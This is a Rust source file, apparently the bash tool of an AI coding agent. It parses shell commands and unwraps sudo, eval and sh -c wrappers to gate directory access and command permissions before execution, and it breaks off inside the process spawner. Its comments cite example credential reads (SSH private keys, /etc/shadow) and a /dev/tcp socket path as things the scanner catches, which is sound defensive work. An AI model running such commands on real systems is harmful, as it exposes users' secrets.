//! The bash tool — port of `tool/shell.ts` (spec M4.4).
//!
//! Pipeline: parse the command with tree-sitter (bash grammar) or the
//! conservative fallback (PowerShell/cmd), scan it for external directories
//! and permission patterns, ask `external_directory` then `bash`, and run
//! through the run loop with the instance timeout (+100 ms grace, kill
//! escalating to force after 3 s), a `maxBytes * 2` rolling output window, a
//! 30 KB metadata preview, and a spill file once the output busts the
//! truncation limits.

pub mod arity;
mod grep;
pub mod id;
pub mod jobs;
pub mod parse;
pub mod prompt;

pub use id::TOOL_ID;

use std::collections::VecDeque;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::Duration;

use serde::Deserialize;
use serde_json::json;

use crate::tool::def::{
    define, Agents, BoxFuture, ExecuteResult, InstanceContext, MetadataInput, ToolCtxRef, ToolDef,
};
use crate::tool::error::ToolError;
use crate::tool::external_directory::{always_glob, contains_path, outside_target};
use crate::tool::shell::parse::{CommandNode, Part};
use crate::tool::truncate::Truncate;

/// `MAX_METADATA_LENGTH` (shell.ts:27).
const MAX_METADATA_LENGTH: usize = 30_000;

/// Grace period between SIGTERM and SIGKILL when killing the process group
/// (TS `forceKillAfter: "3 seconds"`, shell.ts:551/555).
const FORCE_KILL_AFTER: Duration = Duration::from_secs(3);

const CWD: &[&str] = &[
    "cd",
    "chdir",
    "popd",
    "pushd",
    "push-location",
    "set-location",
];

// Leave PowerShell aliases out for now. Common ones like cat/cp/mv/rm/mkdir
// already hit the entries above, and alias normalization should happen in
// one place later so we do not risk double-prompting.
const FILES: &[&str] = &[
    "cd",
    "chdir",
    "popd",
    "pushd",
    "push-location",
    "set-location",
    "rm",
    "cp",
    "mv",
    "mkdir",
    "touch",
    "chmod",
    "chown",
    "cat",
    "get-content",
    "set-content",
    "add-content",
    "copy-item",
    "move-item",
    "remove-item",
    "new-item",
    "rename-item",
];

const CMD_FILES: &[&str] = &[
    "copy", "del", "dir", "erase", "md", "mkdir", "move", "rd", "ren", "rename", "rmdir", "type",
];

const FLAGS: &[&str] = &["-destination", "-literalpath", "-path"];

const SWITCHES: &[&str] = &[
    "-confirm",
    "-debug",
    "-force",
    "-nonewline",
    "-recurse",
    "-verbose",
    "-whatif",
];

// ---------------------------------------------------------------------------
// Scan helpers (shell.ts:127-255)
// ---------------------------------------------------------------------------

/// `unquote` (shell.ts:127-133): strip a matching quote pair.
fn unquote(text: &str) -> &str {
    if text.len() < 2 {
        return text;
    }
    let first = text.as_bytes()[0] as char;
    let last = text.as_bytes()[text.len() - 1] as char;
    if (first == '"' || first == '\'') && first == last {
        return &text[1..text.len() - 1];
    }
    text
}

/// `home` (shell.ts:135-139): `~` expansion.
fn home(text: &str) -> String {
    let home_dir = dirs::home_dir().unwrap_or_default();
    if text == "~" {
        return home_dir.display().to_string();
    }
    if text.starts_with("~/") || text.starts_with("~\\") {
        return home_dir.join(&text[2..]).display().to_string();
    }
    text.to_string()
}

/// A user's home directory, for `~name`.
fn user_home(name: &str) -> PathBuf {
    std::fs::read_to_string("/etc/passwd")
        .ok()
        .and_then(|passwd| {
            passwd.lines().find_map(|line| {
                let mut fields = line.split(':');
                (fields.next() == Some(name))
                    .then(|| fields.nth(4).map(PathBuf::from))
                    .flatten()
            })
        })
        .unwrap_or_else(|| Path::new("/home").join(name))
}

/// What a POSIX shell would make of `text` as far as it can be told without
/// running anything: `~`, `~name`, and `$VAR` / `${VAR}` for variables the
/// shell inherits. Without this `cat $HOME/.ssh/id_rsa` and
/// `cat ~root/.ssh/id_rsa` named no directory at all. Anything else that is
/// dynamic is left for [`dynamic`] to report.
fn posix_expand(text: &str) -> String {
    use std::sync::OnceLock;
    static VAR: OnceLock<regex::Regex> = OnceLock::new();
    let var = VAR.get_or_init(|| {
        regex::Regex::new(r"\$(?:\{([A-Za-z_][A-Za-z0-9_]*)\}|([A-Za-z_][A-Za-z0-9_]*))").unwrap()
    });
    let text = var.replace_all(text, |caps: &regex::Captures<'_>| {
        let name = caps.get(1).or(caps.get(2)).map_or("", |m| m.as_str());
        match std::env::var(name) {
            Ok(value) => value,
            // Not inherited: the command set it itself, so it stays dynamic.
            Err(_) => caps[0].to_string(),
        }
    });
    if let Some(rest) = text.strip_prefix('~') {
        let (name, tail) = rest.split_once('/').unwrap_or((rest, ""));
        if !name.is_empty()
            && name
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || b"_-.".contains(&b))
        {
            return user_home(name).join(tail).display().to_string();
        }
    }
    home(&text)
}

/// Whether an argument of a command we know nothing about reads as a path
/// that could leave the project: absolute, home-relative, or climbing with
/// `..`. URLs are not paths.
fn path_like(text: &str) -> bool {
    if text.contains("://") {
        return false;
    }
    text.starts_with('/')
        || text.starts_with('~')
        || Path::new(text)
            .components()
            .any(|part| part == std::path::Component::ParentDir)
}

/// `envValue` (shell.ts:141-145) — non-win32: a plain case-sensitive lookup.
fn env_value(key: &str) -> String {
    std::env::var(key).unwrap_or_default()
}

/// `auto` (shell.ts:147-152).
fn auto(key: &str, cwd: &str, shell: &str) -> String {
    let name = key.to_uppercase();
    match name.as_str() {
        "HOME" => dirs::home_dir()
            .map(|p| p.display().to_string())
            .unwrap_or_default(),
        "PWD" => cwd.to_string(),
        "PSHOME" => Path::new(shell)
            .parent()
            .map(|p| p.display().to_string())
            .unwrap_or_default(),
        _ => String::new(),
    }
}

/// `expand` (shell.ts:154-160) — PowerShell-style variable expansion.
fn expand(text: &str, cwd: &str, shell: &str) -> String {
    use std::sync::OnceLock;
    static BRACED: OnceLock<regex::Regex> = OnceLock::new();
    static DOLLAR: OnceLock<regex::Regex> = OnceLock::new();
    static AUTO: OnceLock<regex::Regex> = OnceLock::new();
    let braced = BRACED.get_or_init(|| regex::Regex::new(r"(?i)\$\{env:([^}]+)\}").expect("regex"));
    let dollar = DOLLAR
        .get_or_init(|| regex::Regex::new(r"(?i)\$env:([A-Za-z_][A-Za-z0-9_]*)").expect("regex"));
    let auto_re = AUTO.get_or_init(|| {
        // TS: /\$(HOME|PWD|PSHOME)(?=$|[\/])/gi — a lookahead; the Rust
        // regex crate has none, so consume (and re-append) the separator or
        // require end-of-input instead.
        regex::Regex::new(r"(?i)\$(HOME|PWD|PSHOME)(?:([\\/])|$)").expect("regex")
    });

    let text = unquote(text);
    let text = braced.replace_all(text, |caps: &regex::Captures<'_>| env_value(&caps[1]));
    let text = dollar.replace_all(&text, |caps: &regex::Captures<'_>| env_value(&caps[1]));
    let text = auto_re.replace_all(&text, |caps: &regex::Captures<'_>| match caps.get(2) {
        Some(sep) => format!("{}{}", auto(&caps[1], cwd, shell), sep.as_str()),
        None => auto(&caps[1], cwd, shell),
    });
    home(&text)
}

/// `provider` (shell.ts:162-172): filesystem-provider stripping; single-letter
/// drive prefixes pass through.
fn provider(text: &str) -> Option<String> {
    use std::sync::OnceLock;
    static PROVIDER: OnceLock<regex::Regex> = OnceLock::new();
    static PREFIX: OnceLock<regex::Regex> = OnceLock::new();
    let provider_re =
        PROVIDER.get_or_init(|| regex::Regex::new(r"^([A-Za-z]+)::(.*)$").expect("regex"));
    let prefix_re = PREFIX.get_or_init(|| regex::Regex::new(r"^([A-Za-z]+):(.*)$").expect("regex"));

    if let Some(caps) = provider_re.captures(text) {
        if caps[1].to_lowercase() != "filesystem" {
            return None;
        }
        return Some(caps[2].to_string());
    }
    let caps = match prefix_re.captures(text) {
        Some(caps) => caps,
        None => return Some(text.to_string()),
    };
    if caps[1].len() == 1 {
        return Some(text.to_string());
    }
    None
}

/// `dynamic` (shell.ts:174-179): content that cannot be resolved lexically.
fn dynamic(text: &str, ps: bool) -> bool {
    use std::sync::OnceLock;
    static PS_DOLLAR: OnceLock<regex::Regex> = OnceLock::new();
    if text.starts_with('(') || text.starts_with("@(") {
        return true;
    }
    if text.contains("$(") || text.contains("${") || text.contains('`') {
        return true;
    }
    if ps {
        let _ = &PS_DOLLAR;
        // $(?!env:) — a `$` not beginning an `env:` reference (look-around is
        // unsupported by the regex crate; spelled out by hand).
        let lower = text.to_ascii_lowercase();
        lower
            .match_indices('$')
            .any(|(index, _)| !lower[index + 1..].starts_with("env:"))
    } else {
        text.contains('$')
    }
}

/// `prefix` (shell.ts:181-186): cut at the first glob character.
fn glob_prefix(text: &str) -> Option<&str> {
    match text.find(['?', '*', '[']) {
        Some(0) => None,
        Some(index) => Some(&text[..index]),
        // TS: text.slice(0, undefined) — no glob char means the whole text.
        None => Some(text),
    }
}

/// `pathArgs` (shell.ts:188-218).
fn path_args(list: &[Part], ps: bool, cmd: bool) -> Vec<String> {
    if !ps {
        let is_chmod = list.first().map(|p| p.text == "chmod").unwrap_or(false);
        return list
            .iter()
            .skip(1)
            .filter(|item| {
                !(item.text.starts_with('-')
                    || (cmd && item.text.starts_with('/'))
                    || (is_chmod && item.text.starts_with('+')))
            })
            .map(|item| item.text.clone())
            .collect();
    }

    let mut out = Vec::new();
    let mut want = false;
    for item in list.iter().skip(1) {
        if want {
            out.push(item.text.clone());
            want = false;
            continue;
        }
        if item.kind == "command_parameter" {
            let flag = item.text.to_lowercase();
            if SWITCHES.contains(&flag.as_str()) {
                continue;
            }
            want = FLAGS.contains(&flag.as_str());
            continue;
        }
        out.push(item.text.clone());
    }
    out
}

/// `preview` (shell.ts:220-223) — last `MAX_METADATA_LENGTH` bytes.
fn utf16_len(text: &str) -> usize {
    text.chars().map(char::len_utf16).sum()
}

fn preview(text: &str) -> String {
    // TS `text.slice(-MAX_METADATA_LENGTH)` truncates UTF-16 code units,
    // not bytes — a close fit requires an encode_utf16 walk.
    if utf16_len(text) <= MAX_METADATA_LENGTH {
        return text.to_string();
    }
    let skip = utf16_len(text) - MAX_METADATA_LENGTH;
    let mut seen = 0usize;
    let mut start = 0usize;
    for (at, ch) in text.char_indices() {
        if seen >= skip {
            start = at;
            break;
        }
        seen += ch.len_utf16();
        start = at + ch.len_utf8();
    }
    format!("...\n\n{}", &text[start..])
}

/// `tail` (shell.ts:225-255): keep the last lines/bytes, avoiding a UTF-8
/// continuation-byte start when the oldest surviving line alone busts the
/// byte budget.
fn tail(text: &str, max_lines: usize, max_bytes: usize) -> (String, bool) {
    let lines: Vec<&str> = text.split('\n').collect();
    if lines.len() <= max_lines && text.len() <= max_bytes {
        return (text.to_string(), false);
    }

    let mut out: Vec<&str> = Vec::new();
    let mut bytes = 0usize;
    let mut i = lines.len();
    while i > 0 && out.len() < max_lines {
        i -= 1;
        let size = lines[i].len() + usize::from(!out.is_empty());
        if bytes + size > max_bytes {
            if out.is_empty() {
                let buf = lines[i].as_bytes();
                let mut start = buf.len().saturating_sub(max_bytes);
                while start < buf.len() && (buf[start] & 0xc0) == 0x80 {
                    start += 1;
                }
                let slice = &buf[start..];
                out.insert(0, std::str::from_utf8(slice).unwrap_or(""));
            }
            break;
        }
        out.insert(0, lines[i]);
        bytes += size;
    }
    (out.join("\n"), true)
}

/// Lexical `path.normalize`-style resolution: collapse `.`/`..` without
/// touching the filesystem (`path.resolve` on the already-absolute join).
fn normalize(path: &Path) -> PathBuf {
    use std::ffi::OsString;
    use std::path::Component;

    let mut out: Vec<OsString> = Vec::new();
    let mut result = PathBuf::new();
    for component in path.components() {
        match component {
            Component::Prefix(_) => {
                result = PathBuf::from(component.as_os_str());
                out.clear();
            }
            // Onto the drive, not in place of it: `C:\x` is not `\x`.
            Component::RootDir => {
                result.push(component.as_os_str());
                out.clear();
            }
            Component::CurDir => {}
            // `..` above the root clamps to the root (path.resolve).
            Component::ParentDir => {
                out.pop();
            }
            Component::Normal(part) => out.push(part.to_os_string()),
        }
    }
    for part in out {
        result.push(part);
    }
    if result.as_os_str().is_empty() {
        result = PathBuf::from(".");
    }
    result
}

fn resolve_path(root: &Path, text: &str) -> PathBuf {
    let path = Path::new(text);
    if path.is_absolute() {
        normalize(path)
    } else {
        normalize(&root.join(path))
    }
}

fn dirname(path: &Path) -> PathBuf {
    match path.parent() {
        Some(parent) if !parent.as_os_str().is_empty() => parent.to_path_buf(),
        _ => PathBuf::from("."),
    }
}

/// `argPath` (shell.ts:369-376) — resolve a command argument to a path;
/// `None` when it is empty, dynamic or glob-only.
fn arg_path(arg: &str, cwd: &Path, ps: bool, shell: &str) -> Option<PathBuf> {
    let text = if ps {
        expand(arg, &cwd.display().to_string(), shell)
    } else {
        posix_expand(unquote(arg))
    };
    let file = if text.is_empty() {
        None
    } else {
        glob_prefix(&text)
    };
    let file = file?;
    if dynamic(file, ps) {
        return None;
    }
    let next = if ps {
        provider(file)?
    } else {
        file.to_string()
    };
    Some(resolve_path(cwd, &next))
}

// ---------------------------------------------------------------------------
// Scan (shell.ts:378-414)
// ---------------------------------------------------------------------------

/// `Scan` (shell.ts:73-77) — insertion-ordered sets.
#[derive(Debug, Default, Clone)]
pub struct Scan {
    pub dirs: Vec<String>,
    pub patterns: Vec<String>,
    pub always: Vec<String>,
}

impl Scan {
    fn push_dir(&mut self, dir: String) {
        if !self.dirs.contains(&dir) {
            self.dirs.push(dir);
        }
    }

    fn push_pattern(&mut self, pattern: String) {
        if !self.patterns.contains(&pattern) {
            self.patterns.push(pattern);
        }
    }

    fn push_always(&mut self, always: String) {
        if !self.always.contains(&always) {
            self.always.push(always);
        }
    }
}

/// `Shell.name` (core/shell.ts): lowercase basename.
fn shell_name(shell: &str) -> String {
    Path::new(shell)
        .file_name()
        .map(|name| name.to_string_lossy().to_lowercase())
        .unwrap_or_else(|| shell.to_lowercase())
}

/// `Shell.ps` (core/shell.ts).
fn is_ps(shell: &str) -> bool {
    matches!(shell_name(shell).as_str(), "powershell" | "pwsh")
}

async fn is_dir(path: &Path) -> bool {
    tokio::fs::metadata(path)
        .await
        .map(|meta| meta.is_dir())
        .unwrap_or(false)
}

/// A command word as the shell runs it: quotes and a leading backslash
/// removed (`"rm"`, `\rm`), and the binary's name without its directory
/// (`/bin/rm`).
fn command_word(text: &str) -> String {
    let text = unquote(text);
    let text = text.strip_prefix('\\').unwrap_or(text);
    Path::new(text)
        .file_name()
        .map(|name| name.to_string_lossy().into_owned())
        .unwrap_or_else(|| text.to_string())
}

/// Commands that only run another command.
const WRAPPERS: &[&str] = &[
    "env", "sudo", "doas", "command", "builtin", "exec", "nohup", "time", "nice", "ionice",
    "setsid", "stdbuf", "timeout", "busybox",
];
const SHELLS: &[&str] = &["sh", "bash", "zsh", "dash", "ksh", "ash"];

/// The command lines a node runs through another program: `sh -c '…'`,
/// `eval …`, `env X=1 cmd`, `sudo cmd`, `xargs cmd`, `find … -exec cmd ;`.
/// A `bash` rule such as `"rm *": "deny"` is matched against these too;
/// otherwise any of them walks straight past it.
fn inner_command_lines(node: &CommandNode) -> Vec<String> {
    let words: Vec<String> = node.parts.iter().map(|part| part.text.clone()).collect();
    let Some(first) = words.first().map(|word| command_word(word)) else {
        return Vec::new();
    };
    let rest = &words[1..];
    let join = |words: &[String]| words.join(" ");
    let mut out = Vec::new();
    if SHELLS.contains(&first.as_str()) {
        if let Some(index) = rest
            .iter()
            .position(|word| word.starts_with('-') && !word.starts_with("--") && word.contains('c'))
        {
            if let Some(script) = rest.get(index + 1) {
                out.push(unquote(script).to_string());
            }
        }
    } else if first == "eval" {
        out.push(
            rest.iter()
                .map(|word| unquote(word))
                .collect::<Vec<_>>()
                .join(" "),
        );
    } else if first == "xargs" || WRAPPERS.contains(&first.as_str()) {
        // Past the wrapper's own flags (with the value of those that take
        // one), `VAR=value` settings, and a leading number (`timeout 5`,
        // `nice 10`).
        // Which word starts the wrapped command depends on the wrapper's
        // flags and which of them take a value (`sudo -u root rm`,
        // `sudo -nu root rm`, `env -S "rm -rf x"`). Rather than model each
        // one, every word that could start it is tried: the extra patterns
        // are noise, a missed one is a bypass.
        // Every word is tried: the caller refuses a command that unwraps
        // into too many, so nothing is skipped quietly.
        for (index, word) in rest.iter().enumerate() {
            if word.starts_with('-') {
                // A value glued to its flag can be the command itself:
                // `--split-string=rm -rf x`, `-S"rm -rf x"`, `-Srm`.
                if let Some((_, value)) = word.split_once('=') {
                    out.push(unquote(value).to_string());
                }
                if let Some(quote) = word.find(['"', '\'']) {
                    out.push(unquote(&word[quote..]).to_string());
                }
                // In a cluster of short flags the value can start after any
                // of them (`-iSrm`), so every split is tried.
                if !word.starts_with("--") {
                    for (split, _) in word.char_indices().skip(2) {
                        let mut line = unquote(&word[split..]).to_string();
                        for next in &rest[index + 1..] {
                            line.push(' ');
                            line.push_str(next);
                        }
                        out.push(line);
                    }
                }
                continue;
            }
            let mut line = unquote(word).to_string();
            for next in &rest[index + 1..] {
                line.push(' ');
                line.push_str(next);
            }
            out.push(line);
        }
    } else if first == "find" {
        let mut index = 0;
        while index < rest.len() {
            if matches!(
                rest[index].as_str(),
                "-exec" | "-execdir" | "-ok" | "-okdir"
            ) {
                let end = rest[index + 1..]
                    .iter()
                    .position(|word| matches!(unquote(word), ";" | "+" | "\\;"))
                    .map_or(rest.len(), |offset| index + 1 + offset);
                if index + 1 < end {
                    out.push(join(&rest[index + 1..end]));
                }
                index = end;
            }
            index += 1;
        }
    }
    out.retain(|line| !line.trim().is_empty());
    out
}

/// `nodes` plus the commands they run through wrappers, shells and `eval`,
/// so those are scanned and asked about like any other.
///
/// Fails rather than guess: a command nested deeper than this unwraps is
/// refused, and an inner line that will not parse is kept whole as its own
/// pattern so rules still see it.
pub fn with_inner_commands(
    parser: &dyn parse::ShellParser,
    nodes: Vec<CommandNode>,
) -> Result<Vec<CommandNode>, ToolError> {
    const MAX_NODES: usize = 256;
    const MAX_WRAPPER_WORDS: usize = 64;
    const MAX_FLAG_LEN: usize = 200;
    const MAX_WRAPPER_BYTES: usize = 8 * 1024;
    let mut all = nodes;
    let mut index = 0;
    let too_many = || {
        ToolError::Failed(
            "Command nests too many commands to check against the bash permission rules; run it in smaller steps"
                .to_string(),
        )
    };
    while index < all.len() {
        // A wrapper is unwrapped from every word, so its length bounds the
        // work before any of it is done.
        let first = all[index]
            .parts
            .first()
            .map(|part| command_word(&part.text));
        let wraps =
            first.is_some_and(|first| first == "xargs" || WRAPPERS.contains(&first.as_str()));
        // Likewise a flag cluster, which is split at every character.
        let long_flag = all[index].parts.iter().any(|part| {
            part.text.starts_with('-')
                && !part.text.starts_with("--")
                && part.text.len() > MAX_FLAG_LEN
        });
        // And its size: each candidate copies the rest of the command.
        let long_source = all[index].source.len() > MAX_WRAPPER_BYTES;
        if wraps && (all[index].parts.len() > MAX_WRAPPER_WORDS || long_flag || long_source) {
            return Err(too_many());
        }
        for line in inner_command_lines(&all[index]) {
            if all.len() > MAX_NODES {
                return Err(too_many());
            }
            match parser.parse(&line) {
                Ok(inner) => all.extend(inner),
                Err(_) => all.push(CommandNode {
                    parts: line
                        .split_whitespace()
                        .map(|word| Part {
                            kind: "word".to_string(),
                            text: word.to_string(),
                        })
                        .collect(),
                    source: line,
                }),
            }
        }
        if all.len() > MAX_NODES {
            return Err(too_many());
        }
        index += 1;
    }
    Ok(all)
}

/// `collect` (shell.ts:378-414): scan every command node for external
/// directories and the `bash` permission patterns.
pub async fn collect(
    nodes: &[CommandNode],
    cwd: &Path,
    ps: bool,
    shell: &str,
    instance: &InstanceContext,
) -> Scan {
    let mut scan = Scan::default();
    let shell_basename = shell_name(shell);
    let shell_kind = id::to_kind(&shell_basename);
    let mut cwd = cwd.to_path_buf();

    for node in nodes {
        let tokens: Vec<&str> = node.parts.iter().map(|p| p.text.as_str()).collect();
        let cmd = tokens.first().map(|t| {
            if ps || shell_kind == "cmd" {
                t.to_lowercase()
            } else {
                t.to_string()
            }
        });

        if let Some(cmd) = &cmd {
            let posix = !ps && shell_kind != "cmd";
            let listed = FILES.contains(&cmd.as_str())
                || (shell_kind == "cmd" && CMD_FILES.contains(&cmd.as_str()));
            let grep_paths = (posix && SHELLS.contains(&shell_basename.as_str()))
                .then(|| grep::path_args(node))
                .flatten();
            let parsed_grep = grep_paths.is_some();
            // Outside the listed file commands, any POSIX command's arguments
            // are still looked at when they read as a path out of the
            // project (`head /etc/shadow`, `tar -C ~/x`, `cp --target-directory=/etc`).
            let mut args: Vec<(String, bool)> = if let Some(files) = grep_paths {
                files.into_iter().map(|file| (file, true)).collect()
            } else if listed {
                path_args(&node.parts, ps, shell_kind == "cmd")
                    .into_iter()
                    .map(|arg| (arg, true))
                    .collect()
            } else {
                Vec::new()
            };
            if posix && !parsed_grep {
                for part in node.parts.iter().skip(1) {
                    let text = part.text.as_str();
                    if let Some((flag, value)) = text.split_once('=') {
                        // `--opt=path`
                        if flag.starts_with('-') && !value.is_empty() {
                            args.push((value.to_string(), false));
                        }
                    } else if !listed
                        && !text.starts_with('-')
                        // These print their arguments; they open nothing.
                        && !matches!(cmd.as_str(), "echo" | "printf")
                    {
                        args.push((text.to_string(), false));
                    }
                }
            }
            let mut first = None;
            for (arg, known) in args {
                if !known && !path_like(&posix_expand(unquote(&arg))) {
                    continue;
                }
                let resolved = if parsed_grep {
                    // The lexer already resolved the literal spelling.
                    (!arg.is_empty() && arg != "-").then(|| resolve_path(&cwd, &arg))
                } else {
                    arg_path(&arg, &cwd, ps, shell)
                };
                let Some(resolved) = resolved else {
                    continue;
                };
                first.get_or_insert_with(|| resolved.clone());
                if contains_path(&resolved, instance) {
                    continue;
                }
                let resolved = outside_target(&resolved);
                let directory = is_dir(&resolved).await;
                // A guess about an unknown command only counts when it names
                // something real (`grep -r /api/v1 .` does not).
                if !known && !directory && !is_dir(&dirname(&resolved)).await {
                    continue;
                }
                let dir = if directory {
                    resolved
                } else {
                    dirname(&resolved)
                };
                scan.push_dir(dir.display().to_string());
            }
            // `cd elsewhere && cat x`: later arguments resolve from there.
            if posix && matches!(cmd.as_str(), "cd" | "pushd") {
                if let Some(target) = first {
                    cwd = target;
                }
            }
        }

        let is_cwd = cmd.as_deref().is_some_and(|cmd| CWD.contains(&cmd));
        if !tokens.is_empty() && !is_cwd {
            scan.push_pattern(node.source.clone());
            let prefix = arity::prefix(&tokens).join(" ");
            scan.push_always(format!("{prefix} *"));
            // Also as the shell runs it. The source can start with a
            // setting (`X=1 rm …`), a path (`/bin/rm …`) or quoting
            // (`\rm`, `"rm"`), none of which a rule for `rm *` matches.
            if !ps && shell_kind != "cmd" {
                let mut words: Vec<String> = tokens.iter().map(|t| t.to_string()).collect();
                words[0] = command_word(&words[0]);
                let plain = words.join(" ");
                // Only when the command word is what differs: a redirect or
                // a substitution in the source is already in its pattern.
                if words[0] != tokens[0] || !node.source.starts_with(tokens[0]) {
                    scan.push_pattern(plain);
                    let words: Vec<&str> = words.iter().map(String::as_str).collect();
                    scan.push_always(format!("{} *", arity::prefix(&words).join(" ")));
                }
            }
        }
    }

    scan
}

/// Redirect targets that are plain sinks or the process's own streams. Only
/// these are exempt from `external_directory`; the rest of `/dev` is not
/// (`/dev/tcp/host/port` opens a socket in bash, `/dev/shm` is real storage).
fn is_sink(path: &Path) -> bool {
    const SINKS: &[&str] = &[
        "/dev/null",
        "/dev/stdin",
        "/dev/stdout",
        "/dev/stderr",
        "/dev/tty",
    ];
    SINKS.iter().any(|sink| path == Path::new(sink))
        || path.strip_prefix("/dev/fd").is_ok_and(|fd| {
            fd.to_string_lossy().bytes().all(|b| b.is_ascii_digit()) && fd != Path::new("")
        })
}

/// Fold file redirections into the scan. `collect` only looks at command
/// parts, so without this `> /etc/x` would never reach `external_directory`,
/// and a statement with no command (`> file`) would skip the `bash`
/// permission altogether.
pub async fn collect_redirects(
    scan: &mut Scan,
    redirects: &[parse::Redirect],
    cwd: &Path,
    ps: bool,
    shell: &str,
    instance: &InstanceContext,
) {
    for redirect in redirects {
        if let Some(resolved) = arg_path(&redirect.target, cwd, ps, shell) {
            if !is_sink(&resolved) && !contains_path(&resolved, instance) {
                scan.push_dir(dirname(&outside_target(&resolved)).display().to_string());
            }
        }
        // Whatever the statement's shape (`> f`, `cd x > f`, `{ …; } > f`,
        // `a | b > f`), a write must appear in some `bash` pattern. Commands
        // whose own pattern is the redirected statement already cover it.
        if redirect.writes && !scan.patterns.contains(&redirect.source) {
            scan.push_pattern(redirect.source.clone());
            scan.push_always(redirect.source.clone());
        }
    }
}

/// `ask` (shell.ts:263-291): `external_directory` first (one ask with a
/// `dir/*` glob per external dir), then the `bash` permission.
async fn ask(ctx: &ToolCtxRef<'_>, scan: &Scan, command: &str) -> Result<(), ToolError> {
    if !scan.dirs.is_empty() {
        let directories = scan.dirs.clone();
        let globs = directories
            .iter()
            .map(|dir| {
                Path::new(dir)
                    .join("*")
                    .to_string_lossy()
                    .replace('\\', "/")
            })
            .collect::<Vec<_>>();
        let mut always: Vec<String> = Vec::new();
        for dir in &directories {
            let glob = always_glob(Path::new(dir));
            if !always.contains(&glob) {
                always.push(glob);
            }
        }
        ctx.ask
            .ask(crate::tool::def::AskRequest {
                permission: "external_directory".to_string(),
                patterns: globs.clone(),
                always,
                metadata: json!({
                    "command": command,
                    "directories": directories,
                    "patterns": globs,
                }),
            })
            .await?;
    }

    if scan.patterns.is_empty() {
        return Ok(());
    }
    ctx.ask
        .ask(crate::tool::def::AskRequest {
            permission: TOOL_ID.to_string(),
            patterns: scan.patterns.clone(),
            always: scan.always.clone(),
            metadata: json!({
                "command": command,
            }),
        })
        .await
}

// ---------------------------------------------------------------------------
// Spawner seam (TS ChildProcessSpawner)
// ---------------------------------------------------------------------------

/// A spawn request (TS `cmd(input…)` payload, shell.ts:293-310).
#[derive(Debug, Clone)]
pub struct ShellSpawn {
    pub shell: String,
    pub command: String,
    pub cwd: PathBuf,
    /// The session is restricted or was started by outside input: the
    /// process gets the restricted environment whatever the server's
    /// posture (`shell_env::apply_shell_for`).
    pub outside_run: bool,
}

pub type KillFn = Arc<dyn Fn(Duration) -> BoxFuture<'static, ()> + Send + Sync>;

/// A spawned process as the run loop consumes it: merged stdout+stderr
/// chunks, the exit code future (`None` when killed by a signal), and a
/// kill handle that escalates to a force kill after the given delay.
pub struct SpawnedProcess {
    /// The process group the command runs in, led by the shell; 0 for none.
    pub pid: u32,
    pub chunks: tokio::sync::mpsc::Receiver<String>,
    pub exit: BoxFuture<'static, Option<i64>>,
    pub kill: KillFn,
}

pub trait ShellSpawner: Send + Sync {
    fn spawn(&self, request: ShellSpawn) -> BoxFuture<'static, Result<SpawnedProcess, ToolError>>;
}

/// How long output may stay quiet, once the shell has exited, before the
/// pipe is taken to be held by a background process rather than still
/// delivering the command's own last output.
const EXIT_DRAIN_IDLE: Duration = Duration::from_millis(500);
/// The most a background process that keeps printing can hold the call.
const EXIT_DRAIN_MAX: Duration = Duration::from_secs(3);

/// What [`ExitDrain::next`] found.
pub(crate) enum Drained {
    Chunk(String),
    /// Every writer is gone: the output is complete.
    Closed,
    /// A process the command left running still has the pipe open.
    HeldOpen,
}

/// Collects what is left of a command's output after its shell exited.
///
/// The end of the pipe cannot be waited for: `server &` inherits it, and it
/// then closes only when the server stops.
pub(crate) struct ExitDrain {
    deadline: tokio::time::Instant,
}

impl ExitDrain {
    pub(crate) fn start() -> Self {
        ExitDrain {
            deadline: tokio::time::Instant::now() + EXIT_DRAIN_MAX,
        }
    }

    pub(crate) async fn next(&self, chunks: &mut tokio::sync::mpsc::Receiver<String>) -> Drained {
        let now = tokio::time::Instant::now();
        if now >= self.deadline {
            return Drained::HeldOpen;
        }
        let until = self.deadline.min(now + EXIT_DRAIN_IDLE);
        match tokio::time::timeout_at(until, chunks.recv()).await {
            Ok(Some(chunk)) => Drained::Chunk(chunk),
            Ok(None) => Drained::Closed,
            Err(_) => Drained::HeldOpen,
        }
    }
}

/// Decode `bytes`, leaving behind a character cut off at their end.
fn take_text(bytes: &mut Vec<u8>) -> String {
    // At most the last three bytes can be one.
    let cut = (1..=bytes.len().min(3))
        .map(|back| bytes.len() - back)
        .find(|&at| bytes[at] & 0xc0 != 0x80)
        .filter(|&at| {
            matches!(std::str::from_utf8(&bytes[at..]), Err(err) if err.error_len().is_none())
        })
        .unwrap_or(bytes.len());
    let rest = bytes.split_off(cut);
    let text = String::from_utf8_lossy(bytes).into_owned();
    *bytes = rest;
    text
}

/// Forward a child's output until its pipe closes. Once nobody receives it
/// any more the output is still read, and dropped: closing the pipe would
/// kill a server the command left in the background at its next print.
pub(crate) fn spawn_reader<R>(stream: Option<R>, chunk_tx: tokio::sync::mpsc::Sender<String>)
where
    R: tokio::io::AsyncRead + Unpin + Send + 'static,
{
    let Some(mut stream) = stream else { return };
    tokio::spawn(async move {
        use tokio::io::AsyncReadExt;
        let mut chunk_tx = Some(chunk_tx);
        let mut buf = [0u8; 8192];
        // The start of a character whose rest the next read brings.
        let mut partial: Vec<u8> = Vec::new();
        loop {
            let n = match stream.read(&mut buf).await {
                Ok(0) | Err(_) => break,
                Ok(n) => n,
            };
            let Some(tx) = &chunk_tx else { continue };
            partial.extend_from_slice(&buf[..n]);
            let text = take_text(&mut partial);
            if !text.is_empty() && tx.send(text).await.is_err() {
                chunk_tx = None;
            }
        }
        if let (Some(tx), false) = (chunk_tx, partial.is_empty()) {
            let _ = tx
                .send(String::from_utf8_lossy(&partial).into_owned())
                .await;
        }
    });
}

/// Production spawner: `shell -c command`, stdin ignored, detached process
/// group on Unix (`detached: platform !== "win32"`). The child environment
/// is what the host's `shell_env` policy lets through (`crate::shell_env`);
/// TS passes the process environment whole.
#[derive(Debug, Default)]
pub struct TokioSpawner;

impl ShellSpawner for TokioSpawner {
    fn spawn(&self, request: ShellSpawn) -> BoxFuture<'static, Result<SpawnedProcess, ToolError>> {
        Box::pin(async move {
            let mut cmd = tokio::process::Command::new(&request.shell);
            cmd.arg("-c").arg(&request.command);
            cmd.current_dir(&request.cwd);
            crate::shell_env::apply_shell_for(cmd.as_std_mut(), request.outside_run);
            cmd.stdin(std::process::Stdio::null());
            cmd.stdout(std::process::Stdio::piped());
            cmd.stderr(std::process::Stdio::piped());
